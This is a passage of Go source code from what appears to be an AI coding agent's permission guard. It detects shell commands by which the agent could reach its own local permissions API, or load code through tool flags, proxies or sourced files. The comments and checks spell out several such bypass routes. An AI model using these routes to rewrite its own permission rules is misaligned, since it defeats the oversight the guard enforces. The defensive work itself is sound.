		longSet, shortSet = httpieValueOptions, httpieValueShortOptions
	default:
		return false
	}
	if strings.HasPrefix(opt, "--") {
		return !strings.Contains(opt, "=") && longSet[opt]
	}
	for j := 1; j < len(opt); j++ {
		if strings.IndexByte(shortSet, opt[j]) >= 0 {
			return j == len(opt)-1
		}
	}
	return false
}

// bareExpansionTarget reports whether one network command (words[0] is the
// client) has a positional argument that is a bare shell expansion. curl and
// wget fetch every positional URL, so one expansion among them can be the
// request target, whatever the other positionals are. The value word of every
// value-taking option is skipped, so the output of "-o $OUT" is not a positional.
// Literal positionals are judged separately by tokenMayReachPermissionRoute.
func bareExpansionTarget(words []string) bool {
	if len(words) == 0 {
		return false
	}
	client := path.Base(strings.ToLower(words[0]))
	for i := 1; i < len(words); i++ {
		w := words[i]
		if strings.HasPrefix(w, "-") {
			if optionTakesNextWord(client, w) && i+1 < len(words) {
				i++
			}
			continue
		}
		if isWholeWordExpansion(w) {
			return true
		}
	}
	return false
}

// segmentRedirectsURLs reports whether a network command sends its URLs
// somewhere other than their host, or reads them from a file. Such an option
// (a proxy, a connect or resolve override, curl -K, wget -i or -e) can route a
// remote-looking URL to the local server, so every URL on the segment is judged
// by its path regardless of host. A path that names a permission or config
// route, or one a glob or expansion could rewrite, asks. A config or input
// source asks regardless of the visible URLs, because the file it names can add
// its own URL next to them.
func segmentRedirectsURLs(words []string) bool {
	config := configSourceFlag(words) != ""
	if !config && waiverDestinationFlag(rebuildCommandLine(words)) == "" {
		return false
	}
	for _, w := range words[1:] {
		t := strings.Trim(w, `'"`)
		authority, rawPath := splitRawURLToken(t)
		if !strings.Contains(t, "://") && rawPath == "" {
			continue
		}
		if urlMetacharIn(authority+rawPath) || isPermissionAPIPath(t) {
			return true
		}
	}
	return config
}

// commandWord returns a word with the quotes, and the command punctuation that
// can touch it, trimmed from both ends.
func commandWord(f string) string {
	return strings.Trim(strings.Trim(f, `"'`), ";(){}&|")
}

// isBlockWord reports whether a word opens or closes the body of a compound
// command.
func isBlockWord(w string) bool {
	switch w {
	case "do", "done", "then", "else", "elif", "fi", "esac":
		return true
	}
	return false
}

// splitCommandSegments splits the fields of a command line into simple commands,
// at separators and at the punctuation and keywords that end a command. Each
// command comes back as its words, with quotes and punctuation removed.
func splitCommandSegments(fields []string) [][]string {
	var out [][]string
	var cur []string
	flush := func() {
		if len(cur) > 0 {
			out = append(out, cur)
		}
		cur = nil
	}
	for _, f := range fields {
		word, ends := segmentFieldRole(f)
		if word != "" {
			cur = append(cur, word)
		}
		if ends {
			flush()
		}
	}
	flush()
	return out
}

// segmentFieldRole reads one field of a command line for splitCommandSegments:
// word is the command word the field contributes ("" for none), and ends
// reports whether the field closes the segment it is in.
func segmentFieldRole(f string) (word string, ends bool) {
	t := strings.Trim(f, `"'`)
	body := strings.TrimRight(t, ";{()}")
	word = body
	if body == "" || isSeparatorWord(body) || isBlockWord(body) {
		word = ""
	}
	ends = body != t || body == "" || isSeparatorWord(body) || isBlockWord(body)
	return word, ends
}

// lineHasNetworkClient reports whether any word on the line is a network client.
func lineHasNetworkClient(fields []string) bool {
	for _, f := range fields {
		if isNetworkAPIClient(commandWord(f)) {
			return true
		}
	}
	return false
}

// identPrefix returns the leading shell identifier characters of s.
func identPrefix(s string) string {
	n := 0
	for n < len(s) {
		c := s[n]
		if c == '_' || (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (n > 0 && c >= '0' && c <= '9') {
			n++
			continue
		}
		break
	}
	return s[:n]
}

// expansionAssignName returns the redirecting variable a ${NAME:=…} or
// ${NAME=…} expansion in f assigns, or "".
func expansionAssignName(f string) string {
	s := f
	for {
		i := strings.Index(s, "${")
		if i < 0 {
			return ""
		}
		rest := s[i+2:]
		name := identPrefix(rest)
		after := rest[len(name):]
		if name != "" && (strings.HasPrefix(after, ":=") || strings.HasPrefix(after, "=")) && isRedirectEnvName(name) {
			return name
		}
		s = rest
	}
}

// spaceOutOperators puts a space around each unquoted command operator (; & |
// ( ) { }) and keeps a doubled && or || as one operator, so that "HOME=/x;curl"
// reads as three words. Quoted text is left as written, so "a;b" stays one word.
func spaceOutOperators(command string) string {
	var b strings.Builder
	inSingle, inDouble := false, false
	for i := 0; i < len(command); i++ {
		c := command[i]
		switch {
		case inSingle:
			if c == '\'' {
				inSingle = false
			}
			b.WriteByte(c)
		case c == '\\' && i+1 < len(command):
			b.WriteByte(c)
			b.WriteByte(command[i+1])
			i++
		case inDouble:
			if c == '"' {
				inDouble = false
			}
			b.WriteByte(c)
		case c == '\'':
			inSingle = true
			b.WriteByte(c)
		case c == '"':
			inDouble = true
			b.WriteByte(c)
		case strings.IndexByte(";&|(){}", c) >= 0:
			op := string(c)
			if (c == '&' || c == '|' || c == ';') && i+1 < len(command) && command[i+1] == c {
				op = string([]byte{c, c})
				i++
			}
			b.WriteString(" " + op + " ")
		default:
			b.WriteByte(c)
		}
	}
	return b.String()
}

// lineRedirectSignalAll is the union of two views of a command line: the raw
// words with the operators spaced out, and each parsed command on its own. Either
// view can hide a signal the other shows, so a signal from either one counts.
func lineRedirectSignalAll(command string) string {
	trusted := segmentsSplitReliably(command)
	if sig := lineRedirectSignal(splitShellFields(spaceOutOperators(command)), trusted); sig != "" {
		return sig
	}
	if parsed, err := parseShellCommandLine(command); err == nil {
		for _, cmd := range parsed {
			fields := append(append([]string{}, cmd.envVars...), cmd.cmdWords...)
			if sig := lineRedirectSignal(fields, trusted); sig != "" {
				return sig
			}
		}
	}
	return ""
}

// segmentsSplitReliably reports whether the word view of a command line can be
// trusted to separate its commands, which sourcingWordIsArgument relies on.
// spaceOutOperators and splitCommandSegments split on ; & | ( ) { } and the
// keywords, but not on a backtick or a newline, and not on a "$(" inside double
// quotes. Under any of those, a sourcing word is treated as a command.
func segmentsSplitReliably(command string) bool {
	return !strings.ContainsAny(command, "`\n\r") && !strings.Contains(command, "$(")
}

// lineRedirectSignal names the first thing on a command line that can point a
// network client at another connection or another config: a redirecting
// environment assignment (prefix or standalone, exported or not), a source, dot
// or eval, a state-setting builtin or declaration aimed at one of those
// variables, a ${NAME:=…} expansion aimed at one, or any assignment after
// set -a. The check is line-wide and ignores order, because a loop, a function
// or a brace group can run any of these before a client. It returns "" when
// none is present, and it names the variable or the builtin, never a value.
// trusted is segmentsSplitReliably for the line: when false, a source, dot or
// eval word is always a command.
func lineRedirectSignal(fields []string, trusted bool) string {
	allexport := false
	for i := range fields {
		if commandWord(fields[i]) != "set" {
			continue
		}
		for j := i + 1; j < len(fields); j++ {
			a := commandWord(fields[j])
			if a == "-o" && j+1 < len(fields) && commandWord(fields[j+1]) == "allexport" {
				allexport = true
				break
			}
			if !strings.HasPrefix(a, "-") {
				break
			}
			if strings.ContainsRune(a, 'a') {
				allexport = true
			}
		}
	}
	for i, f := range fields {
		w := commandWord(f)
		switch {
		case isRedirectEnvAssignment(w):
			return w[:strings.IndexByte(w, '=')]
		case allexport && isShellAssignment(w):
			return "set -a"
		case isSourcingWord(w) && !(trusted && sourcingWordIsArgument(fields, i)):
			return w
		}
		if name := expansionAssignName(f); name != "" {
			return name
		}
	}
	for _, seg := range splitCommandSegments(fields) {
		if stateSetterSticky(seg) {
			return effectiveHead(seg)
		}
	}
	return ""
}

// isCommandWrapperWord reports whether a word is a builtin that runs the command
// after it: command, builtin or exec.
func isCommandWrapperWord(w string) bool {
	switch path.Base(w) {
	case "command", "builtin", "exec":
		return true
	}
	return false
}

// isSourcingWord reports whether a command word can run another file or string
// and so set any variable: source, the dot command, or eval.
func isSourcingWord(w string) bool {
	return w == "source" || w == "." || w == "eval"
}

// sourcingWordIsArgument reports whether fields[i], a source, dot or eval word,
// is provably an argument rather than a command: it sits after the command word
// of an ordinary command in its own segment. "grep -c . f" and "echo eval" are
// arguments; "if . x", "{ . x; }", "command . x", "exec . x" and "! source x"
// are not. Every doubt keeps the word flagged: a reserved word or a command,
// builtin or exec wrapper heads the segment, the head is not a plain command
// name, or the word is not a bare word of its own. The segment boundaries come
// from segmentFieldRole, the same rule splitCommandSegments uses, and the head
// from commandHeadIndex.
func sourcingWordIsArgument(fields []string, i int) bool {
	want := commandWord(fields[i])
	if !isSourcingWord(want) {
		return false
	}
	start := 0
	for j := i - 1; j >= 0; j-- {
		if _, ends := segmentFieldRole(fields[j]); ends {
			start = j + 1
			break
		}
	}
	var seg []string
	at := -1
	for j := start; j < len(fields); j++ {
		word, ends := segmentFieldRole(fields[j])
		if j == i {
			if word != want {
				return false
			}
			at = len(seg)
		}
		if word != "" {
			seg = append(seg, word)
		}
		if ends && j >= i {
			break
		}
	}
	if at < 0 {
		return false
	}
	first := 0
	for first < len(seg) && isShellAssignment(seg[first]) {
		first++
	}
	if first >= at || isReservedCommandWord(seg[first]) || isCommandWrapperWord(seg[first]) {
		return false
	}
	h := commandHeadIndex(seg)
	if h != first {
		return false
	}
	return plainCommandName(seg[h]) && !isSourcingWord(seg[h])
}

// isReservedCommandWord reports whether a word is a shell keyword that opens or
// closes a compound command, so the word after it is not a plain command.
func isReservedCommandWord(w string) bool {
	switch w {
	case "if", "then", "else", "elif", "fi", "do", "done", "while", "until", "for",
		"in", "select", "case", "esac", "function", "time", "coproc", "{", "}", "!", "[[", "]]":
		return true
	}
	return false
}

var plainCommandNameRE = regexp.MustCompile(`^[A-Za-z0-9_][A-Za-z0-9_./+-]*$`)

// plainCommandName reports whether a word is a bare command name or path
// (grep, ./run.sh, /usr/bin/env) with no quote, expansion or operator in it.
func plainCommandName(w string) bool {
	return plainCommandNameRE.MatchString(w)
}

// commandHeadIndex returns the index of the command word of a simple command,
// skipping leading NAME=value assignments and the command, builtin and exec
// wrappers with their option words. It returns -1 when no command word remains.
func commandHeadIndex(words []string) int {
	wrapped := false
	for i, w := range words {
		switch {
		case isShellAssignment(w):
		case isCommandWrapperWord(w):
			wrapped = true
		case wrapped && strings.HasPrefix(w, "-") && w != "-":
			// An option of command, builtin or exec.
		default:
			return i
		}
	}
	return -1
}

// effectiveHead returns the command word of a simple command once the leading
// command, builtin and exec wrappers and their option words are skipped, so
// "command -p source ./env.sh" gives "source". It returns "" when no command word
// remains.
func effectiveHead(words []string) string {
	i := commandHeadIndex(words)
	if i < 0 {
		return ""
	}
	return path.Base(words[i])
}

// stateSetterSticky reports whether a builtin that sets a variable by name, read,
// printf -v, mapfile, readarray or let, targets one of the redirecting variables
// or a name the shell cannot resolve (an expansion). Such a builtin can change
// the proxy or config variable a later client reads. A read into an unrelated
// name does not.
func stateSetterSticky(words []string) bool {
	i := commandHeadIndex(words)
	if i < 0 {
		return false
	}
	args := words[i+1:]
	switch path.Base(words[i]) {
	case "read", "mapfile", "readarray":
		// Value-taking letters: read -a NAME is a target and the rest are data,
		// mapfile takes -C callbacks, which run code, so any -C is sticky.
		valueLetters, isRead := "CcdnOsu", path.Base(words[i]) == "read"
		if isRead {
			valueLetters = "adinNptu"
		}
		for j := 0; j < len(args); j++ {
			a := args[j]
			if !strings.HasPrefix(a, "-") || a == "-" {
				if stateTargetSticky(a) {
					return true
				}
				continue
			}
			for k := 1; k < len(a); k++ {
				c := a[k]
				if !isRead && c == 'C' {
					return true
				}
				if !strings.ContainsRune(valueLetters, rune(c)) {
					continue
				}
				value := a[k+1:]
				if value == "" {
					if j+1 >= len(args) {
						return true
					}
					j++
					value = args[j]
				}
				if isRead && c == 'a' && stateTargetSticky(value) {
					return true
				}
				break
			}
		}
	case "printf":
		for j, a := range args {
			if a == "-v" {
				return j+1 >= len(args) || stateTargetSticky(args[j+1])
			}
			if strings.HasPrefix(a, "-v") {
				return stateTargetSticky(a[2:])
			}
		}
	case "getopts":
		// getopts OPTSTRING NAME: the second word receives the option letter.
		if len(args) >= 2 && stateTargetSticky(args[1]) {
			return true
		}
	case "declare", "typeset", "local", "export", "readonly":
		// A nameref (-n) can alias any variable, so every -n is sticky. A name
		// that is an expansion, or a redirecting variable with or without a
		// value, is sticky too.
		for _, a := range args {
			if !strings.HasPrefix(a, "-") {
				name, _, _ := strings.Cut(a, "=")
				if stateTargetSticky(name) {
					return true
				}
				continue
			}
			if strings.ContainsRune(a[1:], 'n') {
				return true
			}
		}
	case "let":
		for _, a := range args {
			if name, _, ok := strings.Cut(a, "="); ok && isShellAssignment(a) && stateTargetSticky(name) {
				return true
			}
		}
	}
	return false
}

// stateTargetSticky reports whether the name a state-setting builtin writes to
// is a redirecting variable, or cannot be determined because it is an expansion.
func stateTargetSticky(name string) bool {
	n := strings.Trim(name, `"'`)
	if n == "" {
		return false
	}
	if strings.ContainsAny(n, "$`") {
		return true
	}
	base := assignmentBaseName(n)
	return base != "" && isRedirectEnvName(base)
}

// isShellAssignment reports whether a word has the NAME=value shape of a shell
// variable assignment.
func isShellAssignment(t string) bool {
	return strings.Contains(t, "=") && assignmentBaseName(t) != ""
}

// rawCommandSegments splits the raw fields of a command line at its shell
// separators and returns the segments that start with a network client. Each
// segment is returned from that client on, the form bareExpansionTarget reads.
func rawCommandSegments(fields []string) [][]string {
	var out [][]string
	start := 0
	flush := func(end int) {
		for j := start; j < end; j++ {
			if isNetworkAPIClient(fields[j]) {
				out = append(out, fields[j:end])
				return
			}
		}
	}
	for i, f := range fields {
		if f == "&&" || f == "||" || f == "|" || f == ";" || strings.HasSuffix(f, ";") {
			flush(i)
			start = i + 1
		}
	}
	flush(len(fields))
	return out
}

// loopbackAuthoritySafe reports whether a loopback URL's authority is literal
// apart from a port the shell proves numeric. The userinfo and the host must be
// free of metacharacters. A port with one must be a provably numeric shell
// variable (the same proof the loopback carve-out uses), since a number cannot
// carry a "/" that would move the path.
func loopbackAuthoritySafe(authority string, numericVars map[string]bool) bool {
	hostport := authority
	if at := strings.LastIndexByte(authority, '@'); at >= 0 {
		if urlMetacharIn(authority[:at]) {
			return false
		}
		hostport = authority[at+1:]
	}
	host, port := hostport, ""
	if strings.HasPrefix(hostport, "[") {
		if j := strings.IndexByte(hostport, ']'); j > 0 {
			host = hostport[:j+1]
			port = strings.TrimPrefix(hostport[j+1:], ":")
		}
	} else if i := strings.IndexByte(hostport, ':'); i >= 0 {
		host, port = hostport[:i], hostport[i+1:]
	}
	if urlMetacharIn(host) {
		return false
	}
	if !strings.ContainsAny(port, urlMetacharSet) {
		return true
	}
	return shellPortIsNumeric(port, numericVars)
}

// tokenMayReachPermissionRoute reports whether one word of a network command
// may reach a permission or config route on the local server. It fails closed:
// a loopback URL whose glob or expansion could move the host or the path asks,
// and so does a URL whose host is an expansion, since that host could resolve
// to loopback. A literal remote host never asks, whatever its path.
func tokenMayReachPermissionRoute(tok string, numericVars map[string]bool) bool {
	t := strings.Trim(tok, `'"`)
	authority, rawPath := splitRawURLToken(t)
	if isLocalhostURL(t) {
		// A glob or expansion in the path can name any route, and one in the
		// host or userinfo can move the request off loopback, so both ask. A
		// port expansion is allowed only when the shell proves it numeric (see
		// loopbackAuthoritySafe), because a number cannot inject a path.
		if urlMetacharIn(rawPath) || !loopbackAuthoritySafe(authority, numericVars) {
			return true
		}
		return isPermissionAPIPath(t)
	}
	// A word with whitespace or quotes is a body or a header, not a URL. A host
	// expansion in a real URL could be 127.0.0.1 with any path.
	if strings.ContainsAny(t, " \t\"") {
		return false
	}
	return urlMetacharIn(authority) && (strings.Contains(t, "://") || rawPath != "")
}

// isNetworkAPIClient reports whether a command word is a client that can send
// a request to the local server. The base name is compared, so
// "/usr/bin/curl" is the same client, and the comparison is case-folded.
func isNetworkAPIClient(word string) bool {
	switch path.Base(strings.ToLower(word)) {
	case "curl", "wget", "http", "https":
		return true
	}
	return false
}

// permissionApiLoopback reports whether a network command on the line targets
// the local /api/permissions* API or the /api/config/* routes. The agent could
// flip its own mode, rules, judge or allowed hosts there.
//
// Every command on the line is checked, not only the first word: a request
// after "cd /tmp &&", "env", "sudo" or a $(...) substitution is the same
// request. The line is parsed the way the egress judge parses it, so the
// command words are peeled the same way. A line that does not parse is
// checked from every word position, which fails closed. A URL that a glob or a
// shell expansion could rewrite is asked too, because the route it reaches
// cannot be read off the text.
func permissionApiLoopback(command string) bool {
	command = stripInertHeredocBodies(command)
	if fields := splitShellFields(spaceOutOperators(command)); lineRedirectSignalAll(command) != "" && lineHasNetworkClient(fields) {
		return true
	}
	var fragments [][]string
	if parsed, err := parseShellCommandLine(command); err == nil {
		for _, cmd := range parsed {
			fragments = append(fragments, cmd.cmdWords)
		}
	} else {
		fields := splitShellFields(command)
		for i := range fields {
			fragments = append(fragments, fields[i:])
		}
	}
	numericVars := numericAssignedVars(command)
	for _, fragment := range fragments {
		for _, words := range effectiveCommandWords(fragment) {
			if len(words) < 2 || !isNetworkAPIClient(words[0]) {
				continue
			}
			for i := 1; i < len(words); i++ {
				if tokenMayReachPermissionRoute(words[i], numericVars) {
					return true
				}
			}
			if segmentRedirectsURLs(words) || bareExpansionTarget(words) {
				return true
			}
		}
	}
	// The parser cuts a $(...) out of a word, so a URL such as
	// http://127.0.0.1:4096/$(cat x) reaches the words above as a shorter URL
	// with the expansion lost. The raw fields keep the word whole. When a network
	// client appears anywhere on the line, every raw field is judged as well.
	fields := splitShellFields(command)
	networkOnLine := false
	for _, f := range fields {
		if isNetworkAPIClient(f) {
			networkOnLine = true
			break
		}
	}
	if networkOnLine {
		for _, seg := range rawCommandSegments(fields) {
			if segmentRedirectsURLs(seg) || bareExpansionTarget(seg) {
				return true
			}
		}
		for _, f := range fields {
			if tokenMayReachPermissionRoute(f, numericVars) {
				return true
			}
		}
	}
	return false
}

// isLocalhostURL reports whether an http(s) URL host is loopback (localhost,
// 127.0.0.0/8, ::1, and the inet_aton shorthands a resolver honours). Used for
// the permission-API self-escalation check: a request to a *remote*
// /api/permissions is not our server and is harmless.
//
// This guard must OVER-ask and never under-ask, so it deliberately does not
// trust a single parser:
//
//   - net/url reads userinfo, a bracketed IPv6 literal with or without a port,
//     and a scheme-less authority correctly. It is asked first.
//   - splitURLAuthorityForLoopback is the hand-rolled fallback, because net/url
//     REJECTS an authority whose port is an expansion ("invalid port \":$p\" after
//     host"). A $p port is reachable here, so failing closed on that parse
//     error would let the agent rewrite its own permission rules un-gated.
//
// The two verdicts are OR-ed, which can only ADD a loopback answer — the safe
// direction for this predicate. A hand-rolled strip that was kept inline here
// used to remove the port BEFORE the userinfo, so "http://user:pw@127.0.0.1/"
// was read as host "user" and the guard under-asked; and it could not read
// "[::1]" or "[::1]:4096" at all.
func isLocalhostURL(raw string) bool {
	u := strings.Trim(raw, `'"`)
	if !strings.Contains(u, "://") {
		// curl accepts a scheme-less authority and defaults to http, so
		// "curl 127.0.0.1/api/permissions" reaches the local API. Keep
		// recognising it rather than parsing it as a bare path.
		u = "http://" + u
	}
	if i := strings.Index(u, "://"); i >= 0 {
		switch strings.ToLower(u[:i]) {
		case "http", "https":
		default:
			return false
		}
	}
	// net/url does not case-fold the host, but DNS does, and curl resolves
	// "LOCALHOST" to loopback — so an uppercased spelling must not slip past.
	if parsed, err := url.Parse(u); err == nil {
		if isLoopbackHostForPermissionGuard(strings.ToLower(parsed.Hostname())) {
			return true
		}
	}
	if host, _, ok := splitURLAuthorityForLoopback(u); ok {
		return isLoopbackHostForPermissionGuard(strings.ToLower(host))
	}
	return false
}

func extractPathFromArgs(toolName string, args json.RawMessage) string {
	var params struct {
		Path     string `json:"path"`
		FilePath string `json:"file_path"`
		Pattern  string `json:"pattern"`
		URL      string `json:"url"`
	}
	if err := json.Unmarshal(args, &params); err != nil {
		return ""
	}
	switch toolName {
	case "read", "write", "delete", "edit", "multiedit", "multi_file_edit", "replace_lines", "format", "lsp", "apply_patch", "grep", "rgrep", "repo_overview", "sqlite_schema", "sqlite_query", "sqlite_exec":
		if params.Path != "" {
			return params.Path
		}
		return params.FilePath
	case "glob", "list":
		if params.Pattern != "" {
			return params.Pattern
		}
		return params.Path
	case "webfetch":
		return params.URL
	default:
		return ""
	}
}

// shimUnderWorkDir reports whether shim resolves inside workDir after
// following symlinks. An existing shim (file or symlink) is resolved fully;
// a missing shim resolves its nearest existing ancestor and then verifies
// that no intermediate component is a symlink escaping workDir. This closes
// the hole where project `node_modules` is itself a symlink pointing outside
// the worktree — lexical containment (resolvePath + pathUnderRoot) would
// wrongly pass that.
func shimUnderWorkDir(shim, workDir string) bool {
	workCanon, err := filepath.EvalSymlinks(workDir)
	if err != nil {
		workCanon = filepath.Clean(workDir)
	}
	if canon, err := filepath.EvalSymlinks(shim); err == nil {
		return pathUnderRoot(canon, workCanon)
	}
	cur := shim
	var comps []string
	for {
		if _, err := os.Lstat(cur); err == nil {
			break
		}
		parent := filepath.Dir(cur)
		if parent == cur {
			return false
		}
		comps = append([]string{filepath.Base(cur)}, comps...)
		cur = parent
	}
	baseCanon, err := filepath.EvalSymlinks(cur)
	if err != nil || !pathUnderRoot(baseCanon, workCanon) {
		return false
	}
	for _, c := range comps {
		cur = filepath.Join(cur, c)
		if st, err := os.Lstat(cur); err == nil && st.Mode()&os.ModeSymlink != 0 {
			t, err := filepath.EvalSymlinks(cur)
			if err != nil || !pathUnderRoot(t, workCanon) {
				return false
			}
		}
	}
	return true
}

// nodeModulesBinTool normalizes a project-local package-bin invocation to its
// tool basename (e.g. `./node_modules/.bin/tsc` → `tsc`), or "" when the
// first word is not an in-project node_modules/.bin shim. Containment is
// canonical (see shimUnderWorkDir) and empty workDir fails closed, so a
// similarly-named shim outside the project (or with no project to check
// against) never auto-allows.
//
// base is where a relative word resolves (the chat's active cwd, or the project
// root when none is set; empty means root). root is the containment boundary
// and is always the project root, so a subfolder chat can name its own
// node_modules/.bin but never a shim outside the project.
func nodeModulesBinTool(fields []string, base, root string) string {
	if len(fields) == 0 || root == "" {
		return ""
	}
	slash := strings.ReplaceAll(fields[0], "\\", "/")
	if !strings.Contains(slash, "node_modules/.bin/") {
		return ""
	}
	if base == "" {
		base = root
	}
	if !shimUnderWorkDir(resolvePath(fields[0], base), filepath.Clean(root)) {
		return ""
	}
	return filepath.Base(slash)
}

// trustedToolDirPatterns are toolchain bin dirs (relative to $HOME, glob
// syntax) whose binaries inherit a bare-name allow rule, so a "vp" rule also
// covers ~/.local/share/vite-plus/0.3.2/bin/vp across toolchain upgrades.
var trustedToolDirPatterns = []string{
	".vite-plus/bin",
	".local/share/vite-plus/*/bin",
}

// trustedToolBasename returns the binary name of a path-qualified command word
// that sits in a trusted location — node_modules/.bin inside workDir, or a
// trustedToolDirPatterns dir — and "" for anything else. Allow rules match
// literally, so without this a "vp" rule never covers ./node_modules/.bin/vp;
// restricting it to trusted dirs keeps an arbitrary */vp from inheriting it.
func trustedToolBasename(word, base, root string) string {
	if !strings.Contains(word, "/") {
		return ""
	}
	if bin := nodeModulesBinTool([]string{word}, base, root); bin != "" {
		return bin
	}
	home := os.Getenv("HOME")
	if home == "" {
		return ""
	}
	dir := filepath.Dir(filepath.Clean(resolvePath(word, base)))
	for _, pat := range trustedToolDirPatterns {
		if ok, err := filepath.Match(filepath.Join(home, pat), dir); err == nil && ok {
			return filepath.Base(word)
		}
	}
	return ""
}

// developmentToolInvocation returns the tool name and arguments when fields
// name an explicit formatter, linter, type-checker, or test runner, including
// package-runner and project-local node_modules forms.
func developmentToolInvocation(fields []string, base, root string) (string, []string, bool) {
	if len(fields) == 0 {
		return "", nil, false
	}
	if bin := nodeModulesBinTool(fields, base, root); bin != "" && isDevelopmentTool(bin) {
		return bin, fields[1:], true
	}
	if name, args, ok := runnerToolAndArgs(fields); ok && isDevelopmentTool(name) {
		return name, args, true
	}
	if len(fields) >= 2 {
		name := fields[0] + " " + fields[1]
		if isDevelopmentTool(name) {
			return name, fields[2:], true
		}
	}
	if isDevelopmentTool(fields[0]) {
		return fields[0], fields[1:], true
	}
	return "", nil, false
}

func isDevelopmentTool(name string) bool {
	return formatterLinterTools[name] || testRunnerTools[name]
}

// developmentToolArgsAllowed rejects code-loading flags and checks every
// config, output, cache, and positional path against the shared allowed roots.
func (pm *PermissionManager) developmentToolArgsAllowed(name string, args []string) bool {
	positionalOnly := false
	for i := 0; i < len(args); i++ {
		arg := args[i]
		if strings.ContainsAny(arg, "$`%") {
			return false
		}
		if positionalOnly {
			if isLikelyPathArg(arg) && !pm.developmentToolPathAllowed(arg) {
				return false
			}
			continue
		}
		if arg == "--" {
			positionalOnly = true
			continue
		}
		if name == "pytest" && pytestBundleDenied(arg) {
			return false
		}
		flag, value, hasValue := splitDevelopmentToolFlag(arg)
		if strings.HasPrefix(name, "go ") {
			flag = goFlagSpelling(flag)
		}
		if developmentToolFlagDenied(name, flag) {
			return false
		}
		if flag == "--style" || flag == "-style" {
			if !hasValue {
				if i+1 >= len(args) {
					return false
				}
				i++
				value = args[i]
			}
			if strings.HasPrefix(value, "file:") && !pm.developmentToolPathAllowed(strings.TrimPrefix(value, "file:")) {
				return false
			}
			continue
		}
		// pytest -o/--override-ini can inject code-loading options (addopts=-p plugin,
		// plugins=evil). Check the value before the generic path-flag handler, which
		// would otherwise treat addopts=-pevil_plugin as a benign in-root path.
		if name == "pytest" && (flag == "-o" || flag == "--override-ini") {
			if !hasValue {
				if i+1 >= len(args) {
					return false
				}
				i++
				value = args[i]
			}
			if pytestIniValueInjectsCode(value) {
				return false
			}
			continue
		}
		if formatterLinterPathFlags[flag] {
			if !hasValue {
				if i+1 >= len(args) {
					return false
				}
				i++
				value = args[i]
			}
			if !pm.developmentToolPathAllowed(value) {
				return false
			}
			continue
		}
		if strings.HasPrefix(arg, "-") {
			continue
		}
		if isLikelyPathArg(arg) && !pm.developmentToolPathAllowed(arg) {
			return false
		}
	}
	return true
}

// splitDevelopmentToolFlag normalizes both --flag=value and attached short
// forms such as pytest -pplugin or clang-format -ooutput.c.
func splitDevelopmentToolFlag(arg string) (string, string, bool) {
	if flag, value, ok := strings.Cut(arg, "="); ok {
		return flag, value, true
	}
	for _, short := range []string{"-p", "-c", "-o"} {
		if strings.HasPrefix(arg, short) && len(arg) > len(short) {
			return short, arg[len(short):], true
		}
	}
	return arg, "", false
}

// goFlagSpelling maps Go's accepted --flag spelling onto -flag, which is the
// form goCodeFlags and formatterLinterPathFlags use. Go's flag package treats
// both alike, so a lookup on the raw spelling would miss --exec and --modfile.
func goFlagSpelling(flag string) string {
	if strings.HasPrefix(flag, "--") {
		return flag[1:]
	}
	return flag
}

// goCommandFlagsAllowed rejects the argv flags that make a go subcommand run an
// arbitrary program (-exec, -toolexec, -vettool). Development tools reach the
// same check through developmentToolFlagDenied; this covers the go subcommands
// that are not development tools (go build, go run, go list, ...).
func goCommandFlagsAllowed(cmdWords []string) bool {
	if len(cmdWords) < 2 || cmdWords[0] != "go" {
		return true
	}
	for _, word := range cmdWords[2:] {
		flag, _, _ := splitDevelopmentToolFlag(word)
		if goCodeFlags[goFlagSpelling(flag)] {
			return false
		}
	}
	return true
}

// pytestBundleDenied reports whether a single-dash pytest argument bundles
// options the way argparse reads them left to right: -xp evil is -x then
// -p evil, and -xc/etc/x or -xo addopts=... attach a config path or an
// override-ini. It runs on the raw argument, before splitDevelopmentToolFlag,
// because the "=" cut would hide the bundle. A bundle carrying p, or c/o after
// another letter, falls through to the judge. Plain bundles such as -vvs and
// -rA stay allowed. A lone -c or -o is left to the path/ini checks.
func pytestBundleDenied(arg string) bool {
	if len(arg) < 2 || arg[0] != '-' || arg[1] == '-' {
		return false
	}
	end := 1
	for end < len(arg) && (arg[end] >= 'a' && arg[end] <= 'z' || arg[end] >= 'A' && arg[end] <= 'Z') {
		end++
	}
	run := arg[1:end]
	if strings.ContainsRune(run, 'p') {
		return true
	}
	return len(run) >= 2 && strings.ContainsAny(run, "co")
}

func developmentToolFlagDenied(name, flag string) bool {
	if formatterLinterDeniedFlags[flag] {
		return true
	}
	// Every go subcommand, development tool or not, runs what -exec,
	// -toolexec or -vettool names. Callers pass the spelling goFlagSpelling
	// normalized.
	if strings.HasPrefix(name, "go ") {
		return goCodeFlags[flag]
	}
	switch name {
	case "pytest":
		return flag == "-p" || flag == "--plugin" ||
			flag == "--import-plugin" || flag == "--import" ||
			flag == "--pyargs"
	default:
		return flag == "--parser" || flag == "--transform" ||
			flag == "--setupFiles" || flag == "--globalSetup" ||
			flag == "--testRunner" || flag == "--reporters" ||
			flag == "--preset"
	}
}

// pytestIniValueInjectsCode reports whether the value of a pytest -o or
// --override-ini flag injects code-loading options such as addopts=-p plugin
// or plugins=evil. A plain value like addopts=-q is benign and allowed.
func pytestIniValueInjectsCode(value string) bool {
	// pytest addopts can be comma-separated; check each part.
	for _, part := range strings.Split(value, ",") {
		part = strings.TrimSpace(part)
		if strings.HasPrefix(part, "addopts=") {
			opts := strings.TrimPrefix(part, "addopts=")
			for _, opt := range strings.Fields(opts) {
				if strings.HasPrefix(opt, "-p") {
					return true
				}
			}
		}
		if strings.Contains(part, "plugins=") {
			return true
		}
	}
	return false
}

func (pm *PermissionManager) developmentToolPathAllowed(raw string) bool {
	if raw == "" || strings.ContainsAny(raw, "$`%") || isURLArg(raw) {
		return false
	}
	return pm.IsPathWithinAllowedRoots(resolvePath(raw, pm.relBase()))
}

// developmentToolEnvAllowed checks a command's environment assignments. NODE_OPTIONS
// and GOFLAGS apply to every command, because the processes it starts inherit
// them (npm run build may run go, and GOFLAGS reaches go build). GOFLAGS is
// checked as go test arguments. The remaining keys apply only when name is a
// development tool.
func (pm *PermissionManager) developmentToolEnvAllowed(name string, envVars []string) bool {
	for _, assignment := range envVars {
		key, value, ok := strings.Cut(assignment, "=")
		if !ok {
			continue
		}
		switch key {
		case "NODE_OPTIONS":
			if !nodeOptionsAllowed(splitShellFields(value)) {
				return false
			}
		case "GOFLAGS":
			if !pm.developmentToolArgsAllowed("go test", splitShellFields(value)) {
				return false
			}
		}
		if name == "" {
			continue
		}
		if developmentToolCodeEnv[key] && strings.TrimSpace(value) != "" {
			return false
		}
